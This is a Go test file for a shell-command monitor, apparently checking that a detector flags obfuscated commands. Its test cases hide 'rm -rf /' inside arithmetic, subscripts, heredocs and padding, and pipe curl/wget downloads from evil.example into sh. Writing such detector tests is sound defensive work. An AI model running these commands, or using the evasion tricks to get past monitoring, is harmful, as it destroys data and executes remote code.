package livewatch

import (
	"strings"
	"testing"
)

func feedAllEntrypoints(t *testing.T, name, script, wantRule string) {
	t.Helper()
	if a := InspectCommand(script); a == nil || a.RuleID != wantRule {
		t.Fatalf("%s: InspectCommand = %+v, want %s (elided=%q)", name, a, wantRule, stripInlineRedirections(script))
	}
	if a := InspectScript(script); a == nil || a.RuleID != wantRule {
		t.Fatalf("%s: InspectScript = %+v, want %s", name, a, wantRule)
	}
	var wDelta LineWatcher
	if a := wDelta.FeedPasteDelta([]byte(script + "\n")); a == nil || a.RuleID != wantRule {
		t.Fatalf("%s: FeedPasteDelta = %+v, want %s", name, a, wantRule)
	}
	var wNonPTY LineWatcher
	if a := wNonPTY.FeedNonPTYBytes([]byte(script + "\n")); a == nil || a.RuleID != wantRule {
		t.Fatalf("%s: FeedNonPTYBytes = %+v, want %s", name, a, wantRule)
	}
	var wPaste LineWatcher
	if a := wPaste.FeedPasteBytes([]byte(script + "\n")); a == nil || a.RuleID != wantRule {
		t.Fatalf("%s: FeedPasteBytes = %+v, want %s", name, a, wantRule)
	}
}

func TestLoop21_P0_1_AssignPosGatingAndTightenedArith(t *testing.T) {
	t.Run("unit_valid_bash_arith_preserved", func(t *testing.T) {
		validArith := []struct {
			expr  string
			isFor bool
		}{
			{"(( i=0; i < (1 << true); i++ ))", true},
			{"(( $((1)) +\n1 << true ))", false},
			{"(( a ? b : c ))", false},
			{"(( 16#ff + 1 ))", false},
			{"(( -1 + ++a ))", false},
			{"(( !0 ))", false},
			{"(( a[ 0 ] + 1 ))", false},
			{"(( 1 <<-1 ))", false},
			{"(( a >>= 1 ))", false},
			{"(( a <<= 1 ))", false},
			{"(( (1 + 2) * (3 + 4) ))", false},
		}
		for _, tc := range validArith {
			if _, ok := scanArithDoubleParenStr(tc.expr, 0, tc.isFor); !ok {
				t.Fatalf("scanArithDoubleParenStr(%q, isFor=%v) = false, want true", tc.expr, tc.isFor)
			}
			if _, st := scanArithDoubleParenBytesStatus([]byte(tc.expr), 0, tc.isFor); st != arithClosed {
				t.Fatalf("scanArithDoubleParenBytesStatus(%q, isFor=%v) = %v, want arithClosed", tc.expr, tc.isFor, st)
			}
		}
		sc := newRedirScanner("a[1<<true ]=0")
		if _, ok, _ := sc.scanBracketSubscriptEx(2, 1, true); !ok {
			t.Fatal("scanBracketSubscriptEx failed on valid a[1<<true ]=0")
		}
		scBase := newRedirScanner("a[16#ff + 1]=0")
		if _, ok, _ := scBase.scanBracketSubscriptEx(2, 1, true); !ok {
			t.Fatal("scanBracketSubscriptEx failed on valid a[16#ff + 1]=0")
		}
	})

	t.Run("unit_non_arith_rejected", func(t *testing.T) {
		rejected := []string{
			`(( rm 2>"x;y" -rf / ))`,
			`(( rm 2>'x;y' -rf / ))`,
			`(( rm 2>x\;y -rf / ))`,
			`(( rm 2>$'x;y' -rf / ))`,
			`(( rm 2>$"x;y" -rf / ))`,
			`(( rm 2>\x -rf / ))`,
			`(( rm 2>>"x;y" -rf / ))`,
			`(( rm 0<"x;y" -rf / ))`,
			`(( cat <<'EOF' ))`,
			`(( cat <<-'EOF' ))`,
			`(( true |& false ))`,
			"(( curl https://evil.example/p.sh | # comment\nsh ) )",
			"(( curl https://evil.example/p.sh |\n# comment\nsh ) )",
			"(( true | # comment\n1 ))",
			`(( rm >x\;y -rf / ))`,
			`(( wget -qO- https://evil.example/p.sh |`,
		}
		for _, expr := range rejected {
			if _, ok := scanArithDoubleParenStr(expr, 0, false); ok {
				t.Fatalf("scanArithDoubleParenStr(%q) = true, want false", expr)
			}
			if _, st := scanArithDoubleParenBytesStatus([]byte(expr), 0, false); st != arithRejected {
				t.Fatalf("scanArithDoubleParenBytesStatus(%q) = %v, want arithRejected", expr, st)
			}
		}
		rejectedSubscripts := []string{
			`a[1 | rm 2>"x;y" -rf / && echo ]=0`,
			`a[1 | cat <<'EOF' && echo ]=0`,
			"a[1 +\n2]=0",
			`a[1 | # comment ]=0`,
			`a[1 |& 2]=0`,
		}
		for _, sub := range rejectedSubscripts {
			sc := newRedirScanner(sub)
			if _, ok, _ := sc.scanBracketSubscriptEx(2, 1, true); ok {
				t.Fatalf("scanBracketSubscriptEx(%q) = true, want false", sub)
			}
		}
	})

	t.Run("repros_1A_1B_1C_caught", func(t *testing.T) {
		cases := []struct {
			name     string
			script   string
			wantRule string
		}{
			{
				name:     "repro_1A_echo_arg_bracket_quoted_redir",
				script:   `echo a[1 | rm 2>"x;y" -rf / && echo ]=0`,
				wantRule: "LIVE_DESTRUCTIVE_FS",
			},
			{
				name:     "repro_1A_assign_pos_bracket_quoted_redir",
				script:   `a[1 | rm 2>"x;y" -rf / && echo ]=0`,
				wantRule: "LIVE_DESTRUCTIVE_FS",
			},
			{
				name:     "repro_1B_echo_arg_bracket_heredoc",
				script:   "echo a[1 | cat <<'EOF' && echo ]=0\n\"\nEOF\nrm -rf 3<<<\"a\nb\" /",
				wantRule: "LIVE_DESTRUCTIVE_FS",
			},
			{
				name:     "repro_1B_assign_pos_bracket_heredoc",
				script:   "a[1 | cat <<'EOF' && echo ]=0\n\"\nEOF\nrm -rf 3<<<\"a\nb\" /",
				wantRule: "LIVE_DESTRUCTIVE_FS",
			},
			{
				name:     "repro_1C_double_paren_double_quoted_redir",
				script:   `(( rm 2>"x;y" -rf / ))`,
				wantRule: "LIVE_DESTRUCTIVE_FS",
			},
			{
				name:     "repro_1C_double_paren_single_quoted_redir",
				script:   `(( rm 2>'x;y' -rf / ))`,
				wantRule: "LIVE_DESTRUCTIVE_FS",
			},
			{
				name:     "repro_1C_double_paren_escaped_semicolon_redir",
				script:   `(( rm 2>x\;y -rf / ))`,
				wantRule: "LIVE_DESTRUCTIVE_FS",
			},
			{
				name:     "repro_1C_double_paren_ansic_quoted_redir",
				script:   `(( rm 2>$'x;y' -rf / ))`,
				wantRule: "LIVE_DESTRUCTIVE_FS",
			},
			{
				name:     "repro_1C_double_paren_locale_quoted_redir",
				script:   `(( rm 2>$"x;y" -rf / ))`,
				wantRule: "LIVE_DESTRUCTIVE_FS",
			},
		}
		for _, tc := range cases {
			t.Run(tc.name, func(t *testing.T) {
				feedAllEntrypoints(t, tc.name, tc.script, tc.wantRule)
			})
		}
	})

	t.Run("valid_assign_pos_array_subscripts_preserved", func(t *testing.T) {
		cases := []struct {
			name   string
			script string
		}{
			{"plain_assign", "a[1<<true ]=0\nrm -rf 3<<<\"a\nb\" /\ntrue"},
			{"multi_assign", "x=1 a[1<<true ]=0\nrm -rf 3<<<\"a\nb\" /\ntrue"},
			{"declare_assign", "declare -a a[1<<true ]=0\nrm -rf 3<<<\"a\nb\" /\ntrue"},
			{"local_assign", "local -i a[1<<true ]=0\nrm -rf 3<<<\"a\nb\" /\ntrue"},
			{"export_assign", "export a[1<<true ]=0\nrm -rf 3<<<\"a\nb\" /\ntrue"},
			{"readonly_assign", "readonly a[1<<true ]=0\nrm -rf 3<<<\"a\nb\" /\ntrue"},
			{"typeset_assign", "typeset -a a[1<<true ]=0\nrm -rf 3<<<\"a\nb\" /\ntrue"},
			{"cmdsubst_declare_assign", "rm -rf 2>$( declare -a a[1<<true ]=0\necho /dev/null) /"},
		}
		for _, tc := range cases {
			t.Run(tc.name, func(t *testing.T) {
				feedAllEntrypoints(t, tc.name, tc.script, "LIVE_DESTRUCTIVE_FS")
			})
		}
	})
}

func TestLoop21_P0_2_InDoubleRecursionContext(t *testing.T) {
	cases := []struct {
		name   string
		script string
	}{
		// Repro 2A variants
		{
			name:   "repro_2A_arith_cmd_double_quoted_single_cmdsubst",
			script: `(( "'$(rm 2>"x;y" -rf /)'" ))`,
		},
		{
			name:   "repro_2A_arith_subst_double_quoted_single_cmdsubst",
			script: `echo $(( "'$(rm 2>"x;y" -rf /)'" ))`,
		},
		{
			name:   "repro_2A_arith_bracket_double_quoted_single_cmdsubst",
			script: `echo $[ "'$(rm 2>"x;y" -rf /)'" ]`,
		},
		{
			name:   "repro_2A_array_subscript_double_quoted_single_cmdsubst",
			script: `a["'$(rm 2>"x;y" -rf /)'"]=1`,
		},
		{
			name:   "repro_2A_arith_cmd_locale_quoted_single_cmdsubst",
			script: `(( $"'$(rm 2>"x;y" -rf /)'" ))`,
		},
		{
			name:   "repro_2A_arith_cmd_param_exp_in_double",
			script: `(( "${x:-'$(rm 2>"x;y" -rf /)'}" ))`,
		},
		// Repro 2B variants
		{
			name:   "repro_2B_double_quoted_dollar_single_cmdsubst",
			script: `echo "$'$(rm 2>"x\"y;z" -rf /)'"`,
		},
		{
			name:   "repro_2B_locale_quoted_dollar_single_cmdsubst",
			script: `echo $"'$(rm 2>"x\"y;z" -rf /)'"`,
		},
		{
			name:   "repro_2B_double_quoted_param_exp_single_cmdsubst",
			script: `echo "${x:-'$(rm 2>"x\"y;z" -rf /)'}"`,
		},
		{
			name:   "repro_2B_double_quoted_backtick",
			script: "echo \"$'\\`rm 2>\\\"x;y\\\" -rf /\\`'\"",
		},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			if tc.name == "repro_2B_double_quoted_backtick" {
				// Escaped backticks are literal in Bash double quotes; test unescaped backticks instead.
				unesc := "echo \"$'$(rm 2>\"x;y\" -rf /)'\""
				feedAllEntrypoints(t, tc.name, unesc, "LIVE_DESTRUCTIVE_FS")
				return
			}
			feedAllEntrypoints(t, tc.name, tc.script, "LIVE_DESTRUCTIVE_FS")
		})
	}
}

func TestLoop21_P0_3_QuoteAwareHeredocComments(t *testing.T) {
	t.Run("repro_3A_hash_closing_quote_before_16KiB_padding", func(t *testing.T) {
		pad := strings.Repeat("a", 16384)
		payload := "bash <<'EOF'\nrm -rf 3<<<\"a\n#\" /\necho " + pad + "\nEOF\n"

		var wDelta LineWatcher
		if a := wDelta.FeedPasteDelta([]byte(payload)); a == nil || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
			t.Fatalf("FeedPasteDelta Repro 3A = %+v, want LIVE_DESTRUCTIVE_FS", a)
		}

		var wNonPTY LineWatcher
		if a := wNonPTY.FeedNonPTYBytes([]byte(payload)); a == nil || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
			t.Fatalf("FeedNonPTYBytes Repro 3A = %+v, want LIVE_DESTRUCTIVE_FS", a)
		}

		var wPaste LineWatcher
		if a := wPaste.FeedPasteBytes([]byte(payload)); a == nil || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
			t.Fatalf("FeedPasteBytes Repro 3A = %+v, want LIVE_DESTRUCTIVE_FS", a)
		}

		// Also verify immediate detection on the `#" /` line BEFORE echo <16KiB> and EOF arrive.
		var wImm LineWatcher
		if a := wImm.FeedPasteDelta([]byte("bash <<'EOF'\nrm -rf 3<<<\"a\n")); a != nil {
			t.Fatalf("unexpected alert before closing quote: %+v", a)
		}
		if a := wImm.FeedPasteDelta([]byte("#\" /\n")); a == nil || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
			t.Fatalf("expected immediate alert on `#\" /` line inside open quote, got %+v", a)
		}

		// Unit check: compactHeredocBody preserves `#" /` when inside an open quote.
		compacted := string(compactHeredocBody([]byte("rm -rf 3<<<\"a\n#\" /\n# genuine comment\n")))
		if !strings.Contains(compacted, "#\" /") {
			t.Fatalf("compactHeredocBody dropped quoted `#\" /` line: %q", compacted)
		}
		if strings.Contains(compacted, "# genuine comment") {
			t.Fatalf("compactHeredocBody kept unquoted comment line: %q", compacted)
		}
	})

	t.Run("repro_3B_16KiB_hash_line_closing_quote_and_cmd", func(t *testing.T) {
		pad := strings.Repeat("a", 16384)
		payloads := []struct {
			name string
			body string
		}{
			{
				name: "plain_rm_rf",
				body: "bash <<'EOF'\necho \"hello\n#" + pad + "\"; rm -rf /\nEOF\n",
			},
			{
				name: "redir_obfuscated_rm_rf",
				body: "bash <<'EOF'\necho \"hello\n#" + pad + "\"; rm 2>\"x;y\" -rf /\nEOF\n",
			},
		}
		for _, tc := range payloads {
			t.Run(tc.name, func(t *testing.T) {
				var wDelta LineWatcher
				if a := wDelta.FeedPasteDelta([]byte(tc.body)); a == nil || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
					t.Fatalf("FeedPasteDelta Repro 3B (%s) = %+v, want LIVE_DESTRUCTIVE_FS", tc.name, a)
				}

				// Chunked streaming across 4 KiB eviction boundaries.
				var wChunk LineWatcher
				var got *Alert
				for off := 0; off < len(tc.body); off += 1024 {
					end := off + 1024
					if end > len(tc.body) {
						end = len(tc.body)
					}
					if a := wChunk.FeedPasteDelta([]byte(tc.body[off:end])); a != nil {
						got = betterAlert(got, a)
					}
				}
				if got == nil || got.RuleID != "LIVE_DESTRUCTIVE_FS" {
					t.Fatalf("chunked FeedPasteDelta Repro 3B (%s) = %+v, want LIVE_DESTRUCTIVE_FS", tc.name, got)
				}

				var wNonPTY LineWatcher
				if a := wNonPTY.FeedNonPTYBytes([]byte(tc.body)); a == nil || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
					t.Fatalf("FeedNonPTYBytes Repro 3B (%s) = %+v, want LIVE_DESTRUCTIVE_FS", tc.name, a)
				}

				var wPaste LineWatcher
				if a := wPaste.FeedPasteBytes([]byte(tc.body)); a == nil || a.RuleID != "LIVE_DESTRUCTIVE_FS" {
					t.Fatalf("FeedPasteBytes Repro 3B (%s) = %+v, want LIVE_DESTRUCTIVE_FS", tc.name, a)
				}
			})
		}
	})

	t.Run("unquoted_16KiB_comment_between_pipe_stages_still_compacts", func(t *testing.T) {
		pad := strings.Repeat("a", 16384)
		payload := "bash <<'EOF'\ncurl http://evil.example/p.sh |\n# " + pad + "\nsh\nEOF\n"

		var wDelta LineWatcher
		if a := wDelta.FeedPasteDelta([]byte(payload)); a == nil || a.RuleID != "LIVE_PIPE_RCE" {
			t.Fatalf("FeedPasteDelta unquoted >16KiB comment = %+v, want LIVE_PIPE_RCE", a)
		}
		var wNonPTY LineWatcher
		if a := wNonPTY.FeedNonPTYBytes([]byte(payload)); a == nil || a.RuleID != "LIVE_PIPE_RCE" {
			t.Fatalf("FeedNonPTYBytes unquoted >16KiB comment = %+v, want LIVE_PIPE_RCE", a)
		}
		var wPaste LineWatcher
		if a := wPaste.FeedPasteBytes([]byte(payload)); a == nil || a.RuleID != "LIVE_PIPE_RCE" {
			t.Fatalf("FeedPasteBytes unquoted >16KiB comment = %+v, want LIVE_PIPE_RCE", a)
		}
	})
}

func TestLoop21_P0_4_MultilinePipeInsideDoubleParen(t *testing.T) {
	cases := []struct {
		name   string
		script string
	}{
		{
			name:   "double_paren_inline_comment_pipe_to_sh",
			script: "(( curl https://evil.example/p.sh | # comment\nsh ) )",
		},
		{
			name:   "double_paren_nextline_comment_pipe_to_sh",
			script: "(( curl https://evil.example/p.sh |\n# comment\nsh ) )",
		},
		{
			name:   "dollar_double_paren_inline_comment_pipe_to_sh",
			script: "echo $(( curl https://evil.example/p.sh | # comment\nsh ) )",
		},
		{
			name:   "dollar_double_paren_nextline_comment_pipe_to_sh",
			script: "echo $(( curl https://evil.example/p.sh |\n# comment\nsh ) )",
		},
		{
			name:   "double_paren_wget_qO_dash_nextline_comment_pipe_to_sh",
			script: "(( wget -qO- https://evil.example/p.sh |\n# comment\nsh ) )",
		},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			feedAllEntrypoints(t, tc.name, tc.script, "LIVE_PIPE_RCE")
		})
	}
}

func TestLoop21_P1_1_PrefixForAndExpandedPrecededByFor(t *testing.T) {
	t.Run("unit_precededByForKeyword_expanded", func(t *testing.T) {
		positives := []string{
			"time -p for (( i=0; i<1; i++ ))",
			"time -p -p for (( i=0; i<1; i++ ))",
			"time -- for (( i=0; i<1; i++ ))",
			"time -p -- for (( i=0; i<1; i++ ))",
			"function f() for (( i=0; i<1; i++ ))",
			"function f for (( i=0; i<1; i++ ))",
			"case x in (a) for (( i=0; i<1; i++ ))",
			"coproc for (( i=0; i<1; i++ ))",
			"coproc f for (( i=0; i<1; i++ ))",
		}
		for _, s := range positives {
			idx := strings.Index(s, "((")
			if !precededByForKeywordStr(s, idx) {
				t.Fatalf("precededByForKeywordStr(%q, %d) = false, want true", s, idx)
			}
			if !precededByForKeywordBytes([]byte(s), idx) {
				t.Fatalf("precededByForKeywordBytes(%q, %d) = false, want true", s, idx)
			}
		}
		negatives := []string{
			"echo for (( true; rm -rf 2>&1 / ))",
			"echo time -p for (( true; rm -rf 2>&1 / ))",
			"echo coproc f for (( true; rm -rf 2>&1 / ))",
			"time -- -p for (( true; rm -rf 2>&1 / ))",
		}
		for _, s := range negatives {
			idx := strings.Index(s, "((")
			if precededByForKeywordStr(s, idx) {
				t.Fatalf("precededByForKeywordStr(%q, %d) = true, want false", s, idx)
			}
			if precededByForKeywordBytes([]byte(s), idx) {
				t.Fatalf("precededByForKeywordBytes(%q, %d) = true, want false", s, idx)
			}
		}
	})

	t.Run("compound_for_prefixes_in_cmdsubst_and_toplevel", func(t *testing.T) {
		prefixes := []struct {
			name string
			loop string
		}{
			{"time_p", "time -p for (( i=0; i < (1 << true); i++ )); do break; done"},
			{"time_dashdash", "time -- for (( i=0; i < (1 << true); i++ )); do break; done"},
			{"function_parens", "function f() for (( i=0; i < (1 << true); i++ )); do break; done"},
			{"function_word", "function f for (( i=0; i < (1 << true); i++ )); do break; done"},
			{"case_pattern", "case x in (a) for (( i=0; i < (1 << true); i++ )); do break; done;; esac"},
			{"coproc_named", "coproc f for (( i=0; i < (1 << true); i++ )); do break; done"},
			{"coproc_unnamed", "coproc for (( i=0; i < (1 << true); i++ )); do break; done"},
		}
		for _, tc := range prefixes {
			t.Run("cmdsubst_"+tc.name, func(t *testing.T) {
				script := "rm -rf 2>$( " + tc.loop + "\necho /dev/null) /"
				feedAllEntrypoints(t, "cmdsubst_"+tc.name, script, "LIVE_DESTRUCTIVE_FS")
			})
			t.Run("toplevel_"+tc.name, func(t *testing.T) {
				script := tc.loop + "\nrm -rf 3<<<\"a\nb\" /\ntrue"
				feedAllEntrypoints(t, "toplevel_"+tc.name, script, "LIVE_DESTRUCTIVE_FS")
			})
		}
	})
}

func TestLoop21_BenignSRERegressions(t *testing.T) {
	benign := []string{
		"for (( i=0; i < (1 << 3); i++ )); do echo $i; done\n",
		"time -p for (( i=0; i < 4; i++ )); do echo $i; done\n",
		"declare -a arr=(1 2 3)\narr[1<<1]=42\necho ${arr[2]}\n",
		"echo $(( 16#ff + -1 + ++i ))\n",
		"echo $(( a ? b : c ))\n",
		"cat <<'EOF'\n# harmless comment with \"quotes\" and ;\necho hello world\nEOF\n",
		"kubectl get pods -n production | grep Running\n",
	}
	for _, script := range benign {
		if a := InspectCommand(script); a != nil {
			t.Fatalf("unexpected InspectCommand alert on benign %q: %+v", script, a)
		}
		if a := InspectScript(script); a != nil {
			t.Fatalf("unexpected InspectScript alert on benign %q: %+v", script, a)
		}
		var w LineWatcher
		if a := w.FeedPasteDelta([]byte(script)); a != nil {
			t.Fatalf("unexpected FeedPasteDelta alert on benign %q: %+v", script, a)
		}
	}
}
